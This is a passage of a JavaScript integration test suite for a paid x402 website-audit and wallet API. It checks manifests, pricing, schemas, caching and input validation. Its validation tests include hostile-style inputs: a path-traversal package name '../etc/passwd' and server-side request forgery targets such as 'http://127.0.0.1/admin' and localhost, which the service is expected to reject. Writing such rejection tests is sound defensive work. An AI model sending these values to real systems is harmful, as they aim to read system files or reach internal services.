         ["check_agent_ready", "POST", "/check/agent-ready", "0.004"],
         ["check_prepay", "POST", "/check/prepay", "0.005"],
         ["check_trust_verdict", "POST", "/check/trust-verdict", "0.005"],
         ["check_package_safety", "POST", "/check/package-safety", "0.005"],
         ["generate_llms", "POST", "/generate/llms", "0.005"],
         ["enrich_company", "POST", "/enrich/company", "0.003"],
         ["enrich_lei", "POST", "/enrich/lei", "0.002"]]);
    }
    ok(`${mode}: x402market manifest tools[] (name/method/path/paid/priceUsdc) at /x402market-manifest.json + /.well-known/x402`);
    // true402 manifest merge (round6-a): service.json carries x402:"1.0"
    // string + slug/capabilities/pricing/payment/endpoint, resources kept.
    const t = await (await fetch(`http://localhost:${port}/.well-known/x402-service.json`)).json();
    assert.equal(t.x402, "1.0", "true402 x402 version string");
    assert.equal(t.name, "gabbar-website-audit-api", "true402 name slug");
    assert.ok(t.description.length < 500 && t.description.includes("/enrich/company"), "true402 description <500, names enrich/company");
    assert.ok(t.capabilities.includes("company-enrichment") && t.capabilities.includes("lei-lookup") && t.capabilities.includes("package-safety-check") && t.capabilities.includes("llms-txt-generator") && t.capabilities.includes("security-headers") && t.capabilities.includes("x402-check") && t.capabilities.includes("homograph-check") && t.capabilities.length<=20, "true402 capabilities incl headers+x402+homograph <=20 true402 max");
    assert.ok(t.description.includes("/check/meta|llms|robots|headers|x402"), "true402 description names all checks");
    assert.ok(t.description.includes("/chain/base/wallet") && t.description.includes("report_id+receipt"), "v13 true402 GET-form + receipt copy in source manifest");
    assert.deepEqual(t.pricing, { currency: "USDC", base: "0.01", unit: "request" });
    assert.equal(t.payment.address.toLowerCase(), PAY_TO.toLowerCase(), "true402 payment address");
    assert.equal(t.payment.chain, "base");
    assert.equal(t.payment.facilitator, "https://facilitator.payai.network");
    assert.equal(t.endpoint, `http://localhost:${port}/chain/base/wallet`, "true402 endpoint hero");
    assert.equal(t.resources.length, 14, "resources[] kept for other consumers");
    assert.equal(t.tools.length, 15, "tools[] kept (Entangle superset, 14 paid + health)");
    ok(`${mode}: true402 manifest at /.well-known/x402-service.json (x402 1.0/capabilities/pricing/payment/endpoint + resources/tools)`);
    const homeHtml = await (await fetch(`http://localhost:${port}/`, { headers: { accept: "text/html" } })).text();
    assert.ok(homeHtml.includes('<meta name="mcpmails-verify" content="gabbar-website-audit-api">'), "MCPMails meta on homepage HTML");
    const homeJson = await (await fetch(`http://localhost:${port}/`)).json();
    assert.equal(homeJson.service, "Gabbar Base Wallet + x402 API", "root JSON unchanged for API clients");
    assert.ok(homeHtml.includes("https://shieldz.cash/unlock/gdrO5Ic7NKnZi_eNgIEA"), "Shieldz $9 pack link on homepage");
    assert.equal(homeJson.products?.[0]?.url, "https://shieldz.cash/unlock/gdrO5Ic7NKnZi_eNgIEA", "root JSON products pack");
    assert.equal(agent.products?.[0]?.price, "$9.00", "agent.json products pack price");
    const llmsText = await (await fetch(`http://localhost:${port}/llms.txt`)).text();
    assert.ok(llmsText.includes("https://shieldz.cash/unlock/gdrO5Ic7NKnZi_eNgIEA"), "llms.txt pack link");
    ok(`${mode}: homepage HTML carries mcpmails-verify meta, root JSON unchanged`);
    ok(`${mode}: Shieldz $9 pack linked on homepage/root JSON/agent.json/llms.txt`);
    const sample = await (await fetch(`http://localhost:${port}/sample`)).json();
    assert.equal(sample.sample, true, "free sample labelled");
    assert.ok(sample.products.length === 2, "sample products 2 live storefronts (iamai dead removed)");
    const pricing = await (await fetch(`http://localhost:${port}/pricing`)).json();
    assert.equal(pricing.paid.length, 14, "pricing lists 14 paid routes")
    assert.equal(pricing.paid[0].path, "/chain/base/wallet", "pricing hero first")
    assert.equal(pricing.paid[0].amountAtomic, "5000", "pricing hero atomic 5000");
    assert.ok(pricing.paid.some((x) => x.route === "POST /check/package-safety" && x.price === "$0.005"), "pricing package-safety $0.005");
    assert.equal(pricing.paid.find((x) => x.path === "/enrich/company").amountAtomic, "3000", "pricing enrich/company atomic 3000");
    assert.equal(pricing.paid.find((x) => x.path === "/enrich/lei").amountAtomic, "2000", "pricing enrich/lei atomic 2000");
    assert.ok(sample.company_enrichment_example?.result?.bestMatch?.lei === "HWUPKR0MPOU8FGXBT394", "sample company enrichment Apple LEI");
    assert.ok(sample.lei_example?.result?.verdict === "ACTIVE_ISSUED", "sample lei ACTIVE_ISSUED");
    assert.equal(sample.package_safety_example.result.verdict, "INSTALL_OK", "sample package example");
    assert.equal(openapi.paths["/check/package-safety"].post["x-payment-info"].price.amount, "0.005", "openapi package price");
    assert.ok(openapi.info["x-keywords"].includes("package safety check"), "openapi keywords package");
    assert.ok(!llmsText.includes("iamai.markets/l/") && llmsText.includes("BotBoughtBot tool 755"), "llms cross-links live storefronts only");
    ok(`${mode}: free /sample + /pricing, live storefronts cross-linked`);
    const icon = await fetch(`http://localhost:${port}/icon.svg`);
    assert.equal(icon.status, 200, "icon.svg 200");
    assert.ok((await icon.text()).includes("<svg"), "icon svg body");
    assert.ok(sample.audit_example.audit.fixDetails?.length !== undefined, "sample audit quickFixes+markdown");
    ok(`${mode}: v6 icon + richer sample (quickFixes/markdown/agentFiles)`);
    // v6 promo lane B: agent-card, robots, llms shape, sample/pricing truth
    const cardRes = await fetch(`http://localhost:${port}/.well-known/agent-card.json`);
    assert.equal(cardRes.status, 200, "agent-card 200");
    const card = await cardRes.json();
    assert.equal(card.skills.length, 14, "agent-card skills = 14 paid routes");
    assert.equal(card["x-a2a-compliant"], false, "agent-card honest non-A2A");
    assert.ok(card.skills.every((sk) => sk.id && sk.name && sk.description && sk.tags.length), "agent-card skill shape");
    const robotsTxt = await (await fetch(`http://localhost:${port}/robots.txt`)).text();
    for (const b of ["GPTBot", "ClaudeBot", "PerplexityBot", "Google-Extended", "CCBot", "OAI-SearchBot"])
      assert.ok(robotsTxt.includes(`User-agent: ${b}`), `robots allows ${b}`);
    assert.ok(/^# Gabbar Base Wallet \+ x402 API\n\n> Base wallet snapshot/.test(llmsText), "llms H1 + blockquote summary");
    assert.ok(llmsText.includes("## Paid routes") && llmsText.includes("## Free discovery"), "llms H2 sections");
    assert.ok((llmsText.match(/^- \[/gm) || []).length >= 15, "llms H2 link lists");
    assert.ok(!llmsText.includes("iamai"), "llms no dead iamai link");
    ok(`${mode}: agent-card (14 skills, honest non-A2A) + robots.txt AI bots + llms spec shape`);
    assert.ok(sample.check_examples?.meta && sample.check_examples?.llms && sample.check_examples?.robots &&
      sample.check_examples?.headers && sample.check_examples?.x402, "sample covers single checks");
    assert.ok(sample.generate_llms_example?.result?.llmsTxt && sample.error_example, "sample generate + error shape");
    assert.ok(Array.isArray(sample.audit_example.audit.checks) && sample.audit_example.audit.agentFiles &&
      sample.audit_example.audit.quickFixes && sample.audit_example.audit.markdown, "sample audit composite shape");
    assert.ok(sample.agent_ready_example.result.parts.meta.checks, "sample agent-ready parts are full objects");
    assert.ok(sample.trust_verdict_example.result.note.includes("not a guarantee"), "sample trust note");
    assert.equal(sample.trust_verdict_example.result.phishing.status, "not_listed", "sample trust phishing shape");
    assert.ok(sample.trust_verdict_example.result.redirects && "hops" in sample.trust_verdict_example.result.redirects, "sample trust redirects shape");
    assert.equal(sample.audit_example.audit.accessibility.passed, "6/6", "sample audit WCAG static 6/6");
    assert.ok(sample.audit_example.audit.accessibility.notChecked.some((x) => x.includes("Contrast")), "sample audit contrast notChecked");
    assert.equal(sample.version, "0.20.0", "sample version 0.20.0")
    assert.equal(sample.base_wallet_example.result.check, "base-wallet", "sample hero shape")
    assert.equal(sample.base_wallet_example.receipt.amountAtomic, "5000", "sample hero receipt atomic");
    assert.equal(sample.audit_example.audit.accessibility.contrastStatic.renderedContrastChecked, false,
      "sample contrastStatic not rendered");
    assert.ok(sample.audit_example.audit.accessibility.contrastStatic.pairsChecked >= 2,
      "sample contrastStatic pairs from fixture styles");
    assert.equal(sample.trust_verdict_example.result.lookalike.brandCorpusSize, LOOKALIKE_BRAND_COUNT,
      "sample lookalike brandCorpusSize truth");
    assert.equal(sample.trust_verdict_example.result.tls.chainLength, 2, "sample tls presented chain");
    assert.ok(sample.limits.some((l) => l.includes(`${LOOKALIKE_BRAND_COUNT}-brand`)),
      "limits brand count matches corpus");
    assert.ok(sample.limits.some((l) => l.includes("NOT rendered contrast")),
      "limits contrast honesty");
    assert.ok((tt.resource?.description || "").includes("phishing"), "trust 402 description names phishing check");
    assert.ok(sample.package_safety_example.result.facts && sample.package_safety_example.result.sources.length === 3, "sample package facts+sources");
    assert.ok(pricing.paid.every((x) => x.input && x.amountAtomic && x.priceUsdc && x.currency === "USDC"), "pricing input+atomic+currency per route");
    assert.equal(pricing.paid.find((x) => x.path === "/audit").amountAtomic, "10000", "pricing audit atomic");
    assert.ok(pricing.free.includes("GET /.well-known/agent-card.json") && pricing.free.includes("GET /robots.txt"), "pricing free list complete");
    assert.ok(pricing.limits.length >= 3 && pricing.payment.apiKeyRequired === false, "pricing limits + no-api-key");
    ok(`${mode}: sample exact shapes all routes + pricing truth (atomic/input/free/limits)`);
    const homeRes = await fetch(`http://localhost:${port}/`, { headers: { accept: "text/html" } });
    assert.equal(homeRes.headers.get("x-content-type-options"), "nosniff", "own security headers");
    assert.ok((homeRes.headers.get("content-security-policy") || "").includes("default-src 'none'"), "own CSP");
    assert.ok((homeRes.headers.get("cache-control") || "").includes("max-age=300"), "own cache-control");
    assert.ok(homeHtml.includes('lang="en"') && homeHtml.includes('name="description"') &&
      homeHtml.includes('property="og:title"') && homeHtml.includes('rel="canonical"') &&
      homeHtml.includes("application/ld+json") && homeHtml.includes("<h2>"), "homepage meta/OG/canonical/JSON-LD/h2 dogfood");
    const notFound = await fetch(`http://localhost:${port}/no-such-route`);
    assert.equal(notFound.status, 404); assert.equal((await notFound.json()).ok, false, "404 JSON");
    const badJson = await fetch(`http://localhost:${port}/audit`, { method: "POST", headers: { "content-type": "application/json" }, body: "{bad" });
    assert.equal(badJson.status, 400); assert.equal((await badJson.json()).ok, false, "malformed JSON 400 JSON");
    assert.equal(openapi.info.version, "0.20.0", "openapi version")
    assert.equal(openapi.paths["/chain/base/wallet"].post["x-payment-info"].price.amount, "0.005", "openapi hero price")
    assert.ok(openapi.paths["/chain/base/wallet"].get, "openapi hero GET form");
    assert.ok(openapi.paths["/sample"] && openapi.paths["/pricing"] && openapi.paths["/.well-known/agent-card.json"], "openapi free paths");
    assert.ok(openapi.paths["/audit"].post.responses["422"], "openapi 422 documented");
    ok(`${mode}: dogfood headers/homepage meta, 404+400 JSON, openapi free paths/version`);

    // Lane-B merge: OpenAPI components/refs, manifest schemas, sample vs schema
    const comp = openapi.components?.schemas || {};
    for (const k of ["Error", "Receipt", "Audit", "Check", "X402Check", "AgentReady", "Trust", "Prepay",
      "PackageSafety", "GenerateLlms", "CompanyEnrichment", "LeiLookup",
      "UrlInput", "UrlMethodInput", "PackageInput", "CompanyInput", "LeiInput"])
      assert.ok(comp[k], `openapi component ${k}`);
    assert.equal(openapi.paths["/audit"].post.responses["200"].content["application/json"].schema.$ref,
      "#/components/schemas/Audit", "openapi audit 200 schema ref");
    assert.equal(openapi.paths["/check/x402"].post.responses["200"].content["application/json"].schema.$ref,
      "#/components/schemas/X402Check", "openapi x402 200 schema ref");
    assert.equal(openapi.paths["/check/meta"].post.responses["200"].content["application/json"].schema.$ref,
      "#/components/schemas/Check", "openapi meta 200 schema ref");
    assert.ok(openapi.paths["/check/x402"].post.requestBody.content["application/json"].schema
      .properties.method, "openapi x402 input documents method");
    assert.ok(openapi.paths["/check/prepay"].post.requestBody.content["application/json"].schema
      .properties.method, "openapi prepay input documents method");
    assert.ok(openapi.paths["/check/package-safety"].post.requestBody.content["application/json"].schema
      .properties.package, "openapi package input documents package alias");
    for (const code of ["400", "405", "422", "502", "504"])
      assert.equal(openapi.paths["/audit"].post.responses[code].content["application/json"].schema.$ref,
        "#/components/schemas/Error", `openapi audit ${code} error schema`);
    assert.ok(openapi.info["x-guidance"].includes("never settled/charged"), "openapi no-charge policy");
    assert.ok(manifest.resources.every((r) => r.inputSchema && r.outputSchema),
      "manifest every resource input+output schema");
    assert.ok(manifest.resources.find((r) => r.url.endsWith("/check/prepay")).inputSchema.properties.method,
      "manifest prepay input documents method");
    ok(`${mode}: openapi components+200/error refs+method inputs, manifest input/output schemas`);
    assertSchema(wrap("audit", AuditResult), sample.audit_example, "sample audit vs schema");
    for (const k of ["meta", "llms", "robots", "headers"])
      assertSchema(wrap("result", CheckResult), sample.check_examples[k], `sample ${k} vs schema`);
    assertSchema(wrap("result", X402Result), sample.check_examples.x402, "sample x402 vs schema");
    assertSchema(wrap("result", AgentReadyResult), sample.agent_ready_example, "sample agent-ready vs schema");
    assertSchema(wrap("result", TrustResult), sample.trust_verdict_example, "sample trust vs schema");
    assertSchema(wrap("result", PrepayResult), sample.prepay_example, "sample prepay vs schema");
    assertSchema(wrap("result", PackageResult), sample.package_safety_example, "sample package vs schema");
    assertSchema(wrap("result", GenerateResult), sample.generate_llms_example, "sample generate vs schema");
    assertSchema(wrap("result", EnrichCompanyResult), sample.company_enrichment_example, "sample company enrichment vs schema");
    assertSchema(wrap("result", LeiLookupResult), sample.lei_example, "sample lei vs schema");
    assert.equal(openapi.paths["/enrich/company"].post.responses["200"].content["application/json"].schema.$ref,
      "#/components/schemas/CompanyEnrichment", "openapi enrich/company 200 schema ref");
    assert.equal(openapi.paths["/enrich/lei"].post.responses["200"].content["application/json"].schema.$ref,
      "#/components/schemas/LeiLookup", "openapi enrich/lei 200 schema ref");
    assertSchema(ErrorBody, sample.error_example, "sample error_example vs ErrorBody");
    assert.ok(sample.output_schemas.endsWith("/openapi.json#/components/schemas"), "sample output_schemas pointer");
    assert.ok(pricing.output_schemas.endsWith("/openapi.json#/components/schemas"), "pricing output_schemas pointer");
    assert.ok(pricing.limits.some((l) => l.includes("never settled/charged")), "pricing no-charge policy in limits");
    ok(`${mode}: /sample every example validates vs declared schema + error shape + schema pointers`);
    // bazaar discovery: declared output.schema + complete example in the 402
    const bazaarCheck = async (path, body, label) => {
      const r = await fetch(`http://localhost:${port}${path}`, { method: "POST",
        headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
      assert.equal(r.status, 402, `${label} unpaid 402`);
      const raw = await r.text();
      assert.ok(raw.length < 4000, `${label} slim 402 body ${raw.length}B < 4000 (v19)`);
      const b = JSON.parse(raw).extensions?.bazaar;
      assert.ok(b?.info?.output?.example?.ok, `${label} bazaar compact output example`);
      assert.ok(b.schema?.properties?.input?.properties?.body?.required?.length,
        `${label} bazaar input schema`);
      return b;
    };
    await bazaarCheck("/audit", { url: "https://example.com" }, "audit");
    const bx = await bazaarCheck("/check/x402", { url: "https://example.com/paid" }, "check/x402");
    assert.ok(bx.schema.properties.input.properties.body.properties.method,
      "bazaar x402 input documents method");
    await bazaarCheck("/check/trust-verdict", { url: "https://example.com" }, "trust");
    await bazaarCheck("/check/package-safety", { ecosystem: "npm", name: "express" }, "package");
    await bazaarCheck("/generate/llms", { url: "https://example.com" }, "generate");
    const bec = await bazaarCheck("/enrich/company", { name: "Apple Inc.", country: "US" }, "enrich/company");
    assert.ok(bec.schema.properties.input.properties.body.properties.name, "bazaar enrich/company input documents name");
    const bel = await bazaarCheck("/enrich/lei", { lei: "HWUPKR0MPOU8FGXBT394" }, "enrich/lei");
    assert.ok(bel.schema.properties.input.properties.body.properties.lei, "bazaar enrich/lei input documents lei");
    ok(`${mode}: bazaar slim compact example + body<4KB on paid 402s (audit/x402/trust/package/generate/enrich)`);
    // validation-before-payment hybrid + structured errors (probe-compatible)
    const post = (path, body, headers = {}) => fetch(`http://localhost:${port}${path}`,
      { method: "POST", headers: { "content-type": "application/json", ...headers },
        body: typeof body === "string" ? body : JSON.stringify(body) });
    assert.equal((await post("/audit", {})).status, 402, "empty-body unpaid POST still 402 (probe compat)");
    assert.equal((await post("/check/package-safety", {})).status, 402, "empty package unpaid still 402");
    assert.equal((await fetch(`http://localhost:${port}/audit`)).status, 402, "GET probe still 402");
    assert.equal((await fetch(`http://localhost:${port}/audit`, { method: "HEAD" })).status, 402, "HEAD probe still 402");
    for (const [path, body, label] of [
      ["/audit", { url: "ftp://example.com" }, "ftp url"],
      ["/audit", { url: 123 }, "url not string"],
      ["/check/meta", { url: "http://127.0.0.1/admin" }, "private IP literal"],
      ["/check/meta", { url: "http://[::ffff:127.0.0.1]/" }, "mapped IPv6 private"],
      ["/check/meta", { url: "https://user:pass@example.com/" }, "credential url"],
      ["/check/meta", { url: "http://localhost:4021/" }, "localhost"],
      ["/check/x402", { url: "https://example.com", method: "DELETE" }, "method DELETE"],
      ["/check/package-safety", { ecosystem: "gem", name: "rails" }, "bad ecosystem"],
      ["/check/package-safety", { ecosystem: "npm", name: "../etc/passwd" }, "invalid package name"],
      ["/check/package-safety", { ecosystem: "npm", name: 42 }, "package name not string"],
    ]) {
      const r = await post(path, body);
      assert.equal(r.status, 400, `${label}: present-but-invalid unpaid -> 400, got ${r.status}`);
      const j = await r.json();
      assertSchema(ErrorBody, j, `${label} structured error`);
      assert.equal(j.code, "invalid_input", `${label} code`);
      assert.equal(j.retryable, false, `${label} retryable`);
      assert.equal(r.headers.get("x-request-id"), j.requestId, `${label} X-Request-Id matches body`);
    }
    const dummy = await post("/audit", {}, { "payment-signature": "dummy-not-a-payment" });
    assert.equal(dummy.status, 400, "payment header + missing url -> 400 before verify (not 402)");
    assert.equal((await dummy.json()).code, "invalid_input", "dummy-payment 400 code");
    const dummyPkg = await post("/check/package-safety", {}, { "x-payment": "dummy" });
    assert.equal(dummyPkg.status, 400, "x-payment header + missing name -> 400 before verify");
    ok(`${mode}: pre-payment validation hybrid (empty/GET/HEAD=402, invalid=400 structured, payment-header invalid=400 pre-verify)`);
    const nf = await fetch(`http://localhost:${port}/no-such-route`,
      { headers: { "x-request-id": "test-req-123" } });
    const nfJson = await nf.json();
    assert.equal(nf.status, 404); assert.equal(nfJson.code, "not_found", "404 code");
    assert.equal(nfJson.requestId, "test-req-123", "404 echoes client X-Request-Id");
    assert.equal(nf.headers.get("x-request-id"), "test-req-123", "404 X-Request-Id header");
    assert.ok(nfJson.free_routes?.length && nfJson.sample === "/sample", "404 keeps discovery pointers");
    const bj = await post("/audit", "{bad");
    assert.equal(bj.status, 400); assert.equal((await bj.json()).code, "invalid_json", "invalid JSON code");
    ok(`${mode}: structured 404/invalid_json with code+requestId (client id echoed)`);
    // v10 free surfaces: status/quickstart/security.txt + headers/cache
    const st = await fetch(`http://localhost:${port}/status`);
    assert.equal(st.status, 200, "status 200");
    assert.equal(st.headers.get("cache-control"), "no-store", "status never cached");
    const stJson = await st.json();
    assert.equal(stJson.version, "0.20.0", "status version");
    assert.equal(stJson.paidRoutes, 14, "status paidRoutes 14 (v0.20 hero)");
    assert.equal(stJson.payTo.toLowerCase(), PAY_TO.toLowerCase(), "status payTo unchanged");
    assert.ok(Number.isInteger(stJson.uptimeSeconds) && stJson.uptimeSeconds >= 0, "status process uptime");
    assert.equal(stJson.uptimePercent, null, "status makes no uptime-% claim");
    assert.ok(stJson.startedAt && stJson.serverTime, "status timestamps");
    assert.ok(st.headers.get("ratelimit-limit"), "RateLimit-Limit header");
    assert.ok(st.headers.get("x-ratelimit-remaining") !== null, "X-RateLimit-Remaining header");
    const qs = await (await fetch(`http://localhost:${port}/quickstart`)).json();
    assert.equal(qs.paidCurlUnpaidProbe.length, 14, "quickstart curl for all 13 paid routes");
    assert.ok(qs.paidCurlUnpaidProbe.every((r) => r.curl.includes("curl -i -X POST") && r.amountAtomic), "quickstart curl+atomic per route");
    assert.ok(qs.paidCurlUnpaidProbe.find((r) => r.route === "POST /audit").curl.includes("/audit"), "quickstart audit curl");
    assert.ok(qs.errorsAndRetry.some((e) => e.status === 429 && e.retryable), "quickstart retry table has 429");
    assert.ok(qs.steps.join(" ").includes("never settled/charged"), "quickstart error-charge honesty");
    for (const p of ["/.well-known/security.txt", "/security.txt"]) {
      const sec = await fetch(`http://localhost:${port}${p}`);
      assert.equal(sec.status, 200, `${p} 200`);
      const secText = await sec.text();
      assert.ok(secText.includes("Contact: mailto:dddjd682@gmail.com"), `${p} contact`);
      assert.ok(/Expires: \d{4}-/.test(secText), `${p} RFC9116 Expires`);
      assert.ok(secText.includes("Canonical:"), `${p} canonical`);
    }
    ok(`${mode}: v10 /status (honest process uptime, no SLA claim) + /quickstart (13 curls, retry table) + security.txt RFC9116`);
    // v15 free sponsor/company surface: honest identity, no promises
    const sp = await fetch(`http://localhost:${port}/sponsor`);
    assert.equal(sp.status, 200, "sponsor free 200 (never 402)");
    const spJson = await sp.json();
    assert.equal(spJson.version, "0.20.0", "sponsor version");
    assert.equal(spJson.free, true, "sponsor endpoint free");
    assert.equal(spJson.company.name, "Someta Visual", "sponsor company name");
    assert.equal(spJson.company.founder, "Neyoo", "sponsor founder");
    assert.ok(spJson.company.registrationStatus.includes("not yet a registered company"), "sponsor honest company status");
    assert.equal(spJson.company.website, "https://profound-kashata-dfe154.netlify.app/", "v16 sponsor company website live URL");
    assert.ok(spJson.company.websiteStatus.includes("live on Netlify"), "sponsor website live honest, dedicated domain pending");
    assert.equal(spJson.sponsor.wallet.toLowerCase(), PAY_TO.toLowerCase(), "sponsor wallet = existing payTo");
    assert.equal(spJson.sponsor.currency, "USDC", "sponsor currency USDC");
    assert.ok(spJson.sponsor.terms.join(" ").includes("No equity, token"), "sponsor no equity/token promise");
    assert.ok(spJson.sponsor.terms.join(" ").includes("does not buy an audit result"), "sponsor does not buy result/ranking");
    assert.equal(spJson.paidRoutes, 14, "sponsor paidRoutes 14 (v0.20 hero)");
    assert.ok(pricing.free.includes("GET /sponsor") && pricing.sponsor.endsWith("/sponsor") &&
      pricing.company.name === "Someta Visual" && pricing.company.website === "https://profound-kashata-dfe154.netlify.app/", "pricing sponsor/company pointer + website");
    assert.ok(stJson.sponsor.endsWith("/sponsor") && qs.sponsor.endsWith("/sponsor"), "status/quickstart sponsor pointer");
    assert.ok(openapi.paths["/sponsor"]?.get, "openapi documents /sponsor");
    assert.ok(llmsText.includes("/sponsor") && llmsText.includes("Someta Visual") && llmsText.includes("https://profound-kashata-dfe154.netlify.app/"), "llms sponsor/company+website line");
    assert.ok(homeHtml.includes('href="/sponsor"') && homeHtml.includes('href="https://profound-kashata-dfe154.netlify.app/"'), "homepage sponsor/company website link");
    assert.ok(homeHtml.includes('"url":"https://profound-kashata-dfe154.netlify.app/"'), "homepage JSON-LD provider url = company website");
    ok(`${mode}: v15/v16 free /sponsor Someta Visual (website live, honest trading-name status, wallet=payTo, no equity/token/result promised, discoverable)`);
    // cache: static discovery cacheable + ETag revalidation; 402/errors no-store; Vary on /
    const pr1 = await fetch(`http://localhost:${port}/pricing`);
    assert.ok((pr1.headers.get("cache-control") || "").includes("stale-while-revalidate=60"), "pricing SWR cache");
    const etag = pr1.headers.get("etag");
    assert.ok(etag, "pricing ETag present");
    await pr1.text();
    // raw http: undici fetch forces revalidation (no-cache), curl/browsers get 304
    const pr2status = await new Promise((resolve, reject) => {
      http.get({ host: "localhost", port, path: "/pricing", headers: { "if-none-match": etag } },
        (r) => { r.resume(); r.on("end", () => resolve(r.statusCode)); }).on("error", reject);
    });
    assert.equal(pr2status, 304, "pricing If-None-Match -> 304");
    const probe402 = await fetch(`http://localhost:${port}/audit`);
    assert.equal(probe402.status, 402, "probe still 402");
    assert.equal(probe402.headers.get("cache-control"), "no-store", "402 terms never cached");
    assert.ok(probe402.headers.get("ratelimit-limit"), "402 carries rate-limit headers");
    const rootJsonRes = await fetch(`http://localhost:${port}/`);
    assert.equal(rootJsonRes.headers.get("vary"), "Accept", "root Vary Accept (html vs json)");
    await rootJsonRes.text();
    const healthRes = await fetch(`http://localhost:${port}/health`);
    assert.equal(healthRes.headers.get("cache-control"), "no-store", "health never cached");
    const healthJson = await healthRes.json();
    assert.equal(healthJson.version, "0.20.0", "health version 0.20.0");
    assert.ok(Number.isInteger(healthJson.uptimeSeconds), "health uptimeSeconds");
    ok(`${mode}: v10 cache policy (SWR+ETag 304 discovery, no-store health/status/402, Vary Accept) + rate-limit headers`);
    // OpenAPI examples + free paths + sample scoring shapes
    assert.ok(openapi.info["x-quickstart"].curlUnpaidProbe.length === 14, "openapi x-quickstart 14 curls");
    assert.ok(openapi.paths["/audit"].post.requestBody.content["application/json"].examples.website, "openapi audit examples");
    assert.ok(openapi.paths["/check/package-safety"].post.requestBody.content["application/json"].examples.pypiPinned, "openapi package examples");
    for (const p of ["/status", "/quickstart", "/.well-known/security.txt"])
      assert.ok(openapi.paths[p]?.get, `openapi documents ${p}`);
    assert.equal(sample.audit_example.audit.scoring.score, sample.audit_example.audit.score, "sample audit scoring recomputes");
    assert.equal(sample.trust_verdict_example.result.scoring.score, sample.trust_verdict_example.result.score, "sample trust scoring");
    assert.equal(sample.package_safety_example.result.scoring.score, sample.package_safety_example.result.score, "sample package scoring");
    assert.equal(sample.generate_llms_example.result.scoring.score, sample.generate_llms_example.result.generatedScore, "sample generate scoring");
    assert.ok(pricing.paid.every((x) => x.curlUnpaidProbe?.includes("curl -i -X POST")), "pricing curl per route");
    assert.ok(pricing.free.includes("GET /status") && pricing.free.includes("GET /quickstart") &&
      pricing.free.includes("GET /.well-known/security.txt"), "pricing free list v10 routes");
    ok(`${mode}: v10 OpenAPI examples/x-quickstart/free paths + sample scoring shapes + pricing curls`);
    // 413 + wrong-method 405 structured
    const big = await post("/audit", JSON.stringify({ url: "https://example.com/" + "x".repeat(20000) }));
    assert.equal(big.status, 413, "oversized body 413");
    const bigJson = await big.json();
    assert.equal(bigJson.code, "payload_too_large", "413 code");
    assertSchema(ErrorBody, bigJson, "413 structured error");
    const put = await fetch(`http://localhost:${port}/audit`, { method: "PUT",
      headers: { "content-type": "application/json" }, body: "{}" });
    assert.equal(put.status, 405, "PUT /audit 405 not 404");
    assert.equal(put.headers.get("allow"), "POST, GET", "405 Allow POST, GET");
    assert.equal((await put.json()).code, "method_not_allowed", "405 code");
    ok(`${mode}: v10 structured 413 payload_too_large + PUT paid path 405 Allow:POST,GET`);

    // v11: GET ?url= form (same price/payTo), report_id+receipt envelope,
    // description <500 verified on the live 402 of every paid route.
    const PAID11 = [
      ["/audit", { url: "https://example.com" }, "10000", "?url=https%3A%2F%2Fexample.com"],
      ...["meta", "llms", "robots", "headers", "x402"].map((k) =>
        [`/check/${k}`, { url: "https://example.com" }, "2000", "?url=https%3A%2F%2Fexample.com"]),
      ["/check/agent-ready", { url: "https://example.com" }, "4000", "?url=https%3A%2F%2Fexample.com"],
      ["/check/trust-verdict", { url: "https://example.com" }, "5000", "?url=https%3A%2F%2Fexample.com"],
      ["/check/prepay", { url: "https://example.com/paid" }, "5000", "?url=https%3A%2F%2Fexample.com%2Fpaid"],
      ["/check/package-safety", { ecosystem: "npm", name: "express" }, "5000", "?ecosystem=npm&name=express"],
      ["/generate/llms", { url: "https://example.com" }, "5000", "?url=https%3A%2F%2Fexample.com"],
      ["/enrich/company", { name: "Apple Inc.", country: "US" }, "3000", "?name=Apple%20Inc.&country=US"],
      ["/enrich/lei", { lei: "HWUPKR0MPOU8FGXBT394" }, "2000", "?lei=HWUPKR0MPOU8FGXBT394"],
    ];
    const descLens = {};
    for (const [path, body, amount, getq] of PAID11) {
      const rp = await post(path, body);
      assert.equal(rp.status, 402, `v11 POST ${path} unpaid 402`);
      const tp = JSON.parse(Buffer.from(rp.headers.get("payment-required"), "base64").toString("utf8"));
      const desc = tp.resource?.description || "";
      descLens[path] = desc.length;
      assert.ok(desc.length > 50 && desc.length < 500, `v11 ${path} description ${desc.length} chars <500 (CDP limit)`);
      assert.ok(desc.includes("report_id+receipt"), `v11 ${path} description advertises report_id+receipt`);
      assert.equal(String(tp.accepts?.[0]?.amount), amount, `v11 POST ${path} amount unchanged`);
      assert.equal((tp.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), `v11 POST ${path} payTo unchanged`);
      const rg = await fetch(`http://localhost:${port}${path}${getq}`);
      assert.equal(rg.status, 402, `v11 GET ${path}${getq} unpaid -> 402 probe, got ${rg.status}`);
      const tg = JSON.parse(Buffer.from(rg.headers.get("payment-required"), "base64").toString("utf8"));
      assert.equal(String(tg.accepts?.[0]?.amount), amount, `v11 GET ${path} amount = POST amount`);
      assert.equal((tg.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), `v11 GET ${path} payTo = POST payTo`);
      assert.equal(tg.resource?.description, desc, `v11 GET ${path} description = POST description (<500)`);
      assert.equal(rg.headers.get("cache-control"), "no-store", `v11 GET ${path} 402 never cached`);
      assert.equal((await fetch(`http://localhost:${port}${path}`, { method: "HEAD" })).status, 402,
        `v11 HEAD ${path} probe-only 402`);
    }
    ok(`${mode}: v11/v21 all 14 routes 402 description<500 (max ${Math.max(...Object.values(descLens))} chars), GET ?url= unpaid 402 same amount/payTo/description as POST, no-store, HEAD probe 402`);
    for (const [path, label] of [
      ["/check/headers?url=ftp%3A%2F%2Fexample.com", "GET ftp url"],
      ["/check/meta?url=http%3A%2F%2F127.0.0.1%2Fadmin", "GET private IP"],
      ["/check/meta?url=https%3A%2F%2Fa.example&url=https%3A%2F%2Fb.example", "GET duplicate url param"],
      ["/check/x402?url=https%3A%2F%2Fexample.com&method=DELETE", "GET method DELETE"],
      ["/check/package-safety?ecosystem=gem&name=rails", "GET bad ecosystem"],
      ["/check/package-safety?name=a&name=b", "GET duplicate name param"],
      ["/enrich/company?name=A", "GET enrich 1-char name"],
      ["/enrich/company?name=Apple&country=USA", "GET enrich country USA"],
      ["/enrich/company?name=Apple&limit=99", "GET enrich limit 99"],
      ["/enrich/lei?lei=HWUPKR0MPOU8FGXBT395", "GET lei bad checksum"],
    ]) {
